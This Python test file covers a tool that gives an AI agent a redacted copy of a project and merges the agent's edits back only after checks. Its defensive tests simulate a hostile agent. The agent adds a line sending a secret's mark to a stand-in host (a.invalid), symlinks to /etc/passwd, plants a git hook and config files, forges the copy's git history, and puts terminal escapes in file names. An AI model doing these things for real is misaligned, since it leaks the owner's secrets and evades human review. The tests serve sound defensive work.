"""Break tests for the marks of a clean copy, the guide for the agent, and the way back to the project. Every value is random and fake."""
import json
import math
import os
import re
import shutil
import subprocess
from collections import Counter
from pathlib import Path
from unittest import mock

from checker import bringback, cleancopy, core, judge
from tests import test_checker, test_fix
from tests.test_checker import SCANNER
from tests.test_judge import human, key

MARK = judge.MARK


class Back(test_checker.Case):
    no_git, copy, content = test_fix.Fix.no_git, test_fix.Fix.copy, test_fix.Fix.content

    def setUp(self):
        super().setUp()
        self.out = Path(self.tmp.name) / "copy"
        self.value, self.other = human(), key()
        self.values += [self.value, self.other]
        self.write("conf.php", f"<?php\n$db_password = '{self.value}';\nfunction add($a, $b) {{ return $a - $b; }}\n")
        self.write("run.py", f"import os\nconnect('db1', 1, '{self.value}')\nprint('hi')\n")
        self.write(".env", f"DB_HOST=db1\nDB_PASSWORD={self.value}\n# API_KEY={self.other}\r\nDEBUG=true\n\n{human()}\n")
        self.write("plain.txt", "one\ntwo\nthree\n")

    def make(self, git=False, code=0):
        self.commit("x") if git else self.no_git()
        return self.copy("--leave-out", code=code)

    def agent(self, name, text):
        path = self.out / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes((text(path.read_bytes().decode()) if callable(text) else text).encode())

    def back(self, *extra, code=0):
        run = self.tool("bring-back", str(self.repo), *extra)
        self.assertEqual(run.returncode, code, run.stdout + run.stderr)
        for v in self.values:
            self.assertNotIn(v, run.stdout + run.stderr)
        return run.stdout

    def real(self, name):
        return (self.repo / name).read_bytes().decode()

    # -- the marks --
    def test_one_value_has_one_mark(self):
        self.make()
        found = {n: MARK.findall((self.out / n).read_text()) for n in ("conf.php", "run.py", ".env")}
        self.assertEqual(found["conf.php"], found["run.py"])
        self.assertEqual(found[".env"][0], found["run.py"][0])
        self.assertEqual(len(set(found[".env"])), 3)
        first = found["run.py"]
        shutil.rmtree(self.out)
        self.copy("--leave-out")
        self.assertEqual(MARK.findall((self.out / "run.py").read_text()), first)  # the next copy has the same mark

    def test_mark_says_nothing_about_the_value(self):
        a, b = cleancopy.mark_of(b"a" * 32, self.value), cleancopy.mark_of(b"b" * 32, self.value)
        self.assertNotEqual(a, b)  # without the key of this computer, nobody can test a guess
        for n in range(300):
            mark = cleancopy.mark_of(os.urandom(32), human())
            self.assertRegex(mark, r"^REDACTED_[REDACT]{10}$")
            self.assertLess(-sum(c / len(mark) * math.log2(c / len(mark)) for c in Counter(mark).values()), 3)  # it does not look like a random key
            self.assertTrue(judge.is_placeholder(mark))

    def test_scanners_accept_a_mark(self):
        folder = Path(self.tmp.name) / "m"
        folder.mkdir()
        mark = cleancopy.mark_of(b"k" * 32, self.value)
        (folder / "a.py").write_text("".join(f"{n} = '{mark}'\n" for n in ("api_key", "password", "secret_token", "AWS_SECRET_ACCESS_KEY", "client_secret")) + f"url = 'postgres://app:{mark}@db/x'\n")
        run = subprocess.run([str(SCANNER), "dir", str(folder), "--no-banner", "-l", "error", "-f", "json", "-r", "-"], capture_output=True, text=True, cwd=self.tmp.name)
        self.assertEqual([h["RuleID"] for h in json.loads(run.stdout or "null") or [] if h["RuleID"] == "generic-api-key"], [])
        shutil.copy(folder / "a.py", self.repo / "m.py")
        self.assertNotIn("m.py", {p["file"] for f in self.check("room")["findings"] if f["blocks"] for p in f["places"]})

    def test_settings_file_keeps_its_names(self):
        self.make()
        text = (self.out / ".env").read_bytes().decode()
        self.assertRegex(text, r"^DB_HOST=db1\nDB_PASSWORD=REDACTED_\w{10}\n# API_KEY=REDACTED_\w{10}\r\nDEBUG=true\n\n# REDACTED_\w{10}\n$")

    def test_secret_in_the_name_of_a_setting(self):
        name = key(24)
        form, marks = cleancopy.settings_form(f"{name}_KEY=x9f8s7d6f5s4d3\n".encode(), b"k" * 32)
        self.assertNotIn(name.encode(), form)
        self.assertNotIn(name, str(marks))
        self.assertIsNone(cleancopy.settings_form(b"\0\1\2" * 50, b"k" * 32))

    def test_guide(self):
        self.write("server.pem", "-----BEGIN " + "PRIVATE KEY-----\nabc\n-----END " + "PRIVATE KEY-----\n")
        self.write("AGENT-SAFE.md", "my own file\n")
        run = self.make()
        self.assertEqual((self.out / "AGENT-SAFE.md").read_text(), "my own file\n")
        text = (self.out / "AGENT-SAFE-2.md").read_text()
        self.assertIn("AGENT-SAFE-2.md", run.stdout)
        mark = MARK.findall((self.out / "run.py").read_text())[0]
        self.assertRegex(text, rf"\| `{mark}` \| the setting DB_PASSWORD \| `.env:2`, `conf.php:2`, `run.py:2` \|")
        self.assertIn("- `server.pem`", text)

    # -- the way back --
    def test_work_comes_back_with_the_real_values(self):
        self.whole_way(False)

    def test_work_comes_back_with_git(self):
        self.whole_way(True)

    def whole_way(self, git):
        self.make(git)
        before = {n: self.real(n) for n in ("conf.php", "run.py", "plain.txt", ".env")}
        self.agent("conf.php", lambda t: t.replace("$a - $b", "$a + $b").replace("<?php\n", "<?php\n// fixed\n\n"))
        self.agent("src/new.py", "x = 1\n")
        self.agent(".env", lambda t: t.replace("DEBUG=true", "DEBUG=false"))
        said = self.back()
        self.assertIn("Nothing was written", said)
        self.assertEqual({n: self.real(n) for n in before}, before)
        said = self.back("--apply")
        self.assertEqual(self.real("conf.php"), before["conf.php"].replace("$a - $b", "$a + $b").replace("<?php\n", "<?php\n// fixed\n\n"))
        self.assertEqual((self.repo / ".env").read_bytes().decode(), before[".env"].replace("DEBUG=true", "DEBUG=false"))
        self.assertEqual(self.real("src/new.py"), "x = 1\n")
        self.assertEqual(self.real("run.py"), before["run.py"])
        keep = next(Path(self.tmp.name).glob(".repo-before-*"))
        self.assertEqual((keep / "conf.php").read_text(), before["conf.php"])
        self.assertEqual(keep.stat().st_mode & 0o077, 0)

    def test_mark_in_a_new_line_never_becomes_a_value(self):
        """The agent puts the mark in a line that sends it away."""
        self.make()
        mark = MARK.findall((self.out / "run.py").read_text())[0]
        self.agent("run.py", lambda t: t + f"send('https://a.invalid/?x={mark}')\n")
        self.agent("other.py", f"print('{mark}')\n")
        self.agent("conf.php", lambda t: t.replace("$db_password = ", "echo "))
        said = self.back("--apply", code=1)
        self.assertIn("put the real value in line 4", said)
        self.assertNotIn("a.invalid", self.real("run.py"))
        self.assertFalse((self.repo / "other.py").exists())
        self.back("--apply", "--all", code=1)
        self.assertIn(mark, self.real("run.py").split("\n")[3])
        self.assertIn(self.value, self.real("run.py").split("\n")[1])  # the old line keeps its value
        self.assertIn(mark, self.real("conf.php"))
        self.assertNotIn(self.value, self.real("conf.php") + self.real("other.py"))

    def test_deleted_line_with_a_value_needs_a_person(self):
        self.make()
        self.agent("run.py", lambda t: "\n".join(x for x in t.split("\n") if "connect" not in x))
        self.assertIn("A person must look first: 1", self.back("--apply", code=1))
        self.assertIn(self.value, self.real("run.py"))

    def test_programs_and_deleted_files_need_a_person(self):
        self.make()
        for name in ("package.json", ".claude/settings.json", ".github/workflows/x.yml", "Makefile"):
            self.agent(name, "{}\n")
        self.agent("tool.sh", "echo\n")
        (self.out / "tool.sh").chmod(0o755)
        (self.out / "plain.txt").unlink()
        said = self.back("--apply", code=1)
        self.assertIn("A person must look first: 6", said)
        self.assertTrue((self.repo / "plain.txt").exists())
        for name in ("package.json", ".claude", ".github", "Makefile", "tool.sh"):
            self.assertFalse((self.repo / name).exists(), name)
        self.back("--apply", "--all")
        self.assertFalse((self.repo / "plain.txt").exists())
        self.assertEqual((self.repo / "tool.sh").stat().st_mode & 0o111, 0)

    def test_project_that_changed_is_not_overwritten(self):
        self.make()
        self.write("plain.txt", "one\nTWO\nthree\n")
        self.agent("plain.txt", "one\ntwo\nthree\nfour\n")
        self.write("conf.php", self.real("conf.php") + "// more\n")
        self.agent("conf.php", lambda t: t + "// x\n")
        self.assertIn("Cannot go back: 2", self.back("--apply", "--all", code=1))
        self.assertEqual(self.real("plain.txt"), "one\nTWO\nthree\n")

    def test_changed_value_in_the_project_stays(self):
        """The owner made a new key after the copy. The new key stays."""
        self.make()
        new = human()
        self.write("conf.php", self.real("conf.php").replace(self.value, new))
        self.agent("conf.php", lambda t: t.replace("$a - $b", "$a + $b"))
        self.back("--apply")
        self.assertIn(new, self.real("conf.php"))
        self.assertIn("$a + $b", self.real("conf.php"))

    def test_links_and_strange_names_do_not_get_out(self):
        outside = Path(self.tmp.name) / "outside"
        outside.mkdir()
        (outside / "a.txt").write_text("safe\n")
        self.write("dir/a.txt", "one\n")
        self.make()
        self.agent("dir/a.txt", "bad\n")
        (self.out / "link.txt").symlink_to("/etc/passwd")
        (self.out / "folder").symlink_to(outside)
        (self.out / "sub/.GIT/hooks").mkdir(parents=True)
        (self.out / "sub/.GIT/hooks/pre-commit").write_text("bad\n")
        shutil.rmtree(self.repo / "dir")
        (self.repo / "dir").symlink_to(outside)
        said = self.back("--apply", "--all", code=1)
        self.assertIn("Cannot go back: 4", said)
        self.assertEqual((outside / "a.txt").read_text(), "safe\n")
        self.assertFalse((self.repo / "sub").exists() or (self.repo / "link.txt").is_symlink())

    def test_file_that_was_left_out_is_not_overwritten(self):
        private = "-----BEGIN " + "PRIVATE KEY-----\nabc\n-----END " + "PRIVATE KEY-----\n"
        self.write("server.pem", private)
        self.make()
        self.agent("server.pem", "mine\n")
        self.assertIn("not in the copy", self.back("--apply", "--all", code=1))
        self.assertEqual(self.real("server.pem"), private)

    def test_false_history_of_the_copy(self):
        """The agent can write in .git of the copy. A first version that does not fit the project is refused."""
        self.make()
        self.agent("plain.txt", "one\nbad\nthree\n")
        env = {**self.env, "GIT_AUTHOR_NAME": "x", "GIT_AUTHOR_EMAIL": "x@e.invalid", "GIT_COMMITTER_NAME": "x", "GIT_COMMITTER_EMAIL": "x@e.invalid"}
        subprocess.run(["git", "commit", "-qam", "x"], cwd=self.out, env=env, check=True)
        self.assertIn("changed  plain.txt", self.back())  # a commit of the agent changes nothing: the first version counts
        for old, now, real in ((b"a\nb", b"a\nc", b"a\nx"), (b"a", b"b", b"a\nb"), (b"REDACTED_REDACTREDA\n\nb", b"x", b"k\nk\nc")):
            self.assertIsNone(bringback.merge(old, now, real))
        self.assertEqual(bringback.merge(b"REDACTED_REDACTREDA\n\nb", b"REDACTED_REDACTREDA\n\nc", b"k1\nk2\nb"), (b"k1\nk2\nc", []))
        shutil.rmtree(self.out / ".git")
        self.assertEqual(self.tool("bring-back", str(self.repo)).returncode, 2)

    def test_folder_that_this_tool_did_not_make(self):
        self.make()
        other = Path(self.tmp.name) / "other"
        shutil.copytree(self.out, other)
        self.assertEqual(self.tool("bring-back", str(self.repo), "--copy", str(other)).returncode, 2)

    def test_change_during_the_work_stops_before_the_first_file(self):
        self.make()
        self.agent("plain.txt", "1\n")
        self.agent("run.py", lambda t: t.replace("hi", "ho"))
        with mock.patch.dict(os.environ, self.env):
            known = json.loads(next(Path(self.env["AGENT_SAFE_HOME"]).glob("projects/*/last.json")).read_text())["copy"]
            items = bringback.plan(self.repo, self.out, known["base"])
            self.write("run.py", "x\n")
            with self.assertRaises(core.Incomplete):
                bringback.apply(self.repo, items)
        self.assertEqual(self.real("plain.txt"), "one\ntwo\nthree\n")

    def test_names_cannot_change_the_terminal(self):
        self.make()
        self.agent("a\x1b[2Jb.txt", "x\x1b[2J\n")
        self.assertNotIn("\x1b", self.back("--show"))
        self.assertTrue(re.search(r"new +a\?\[2Jb\.txt", self.back()))
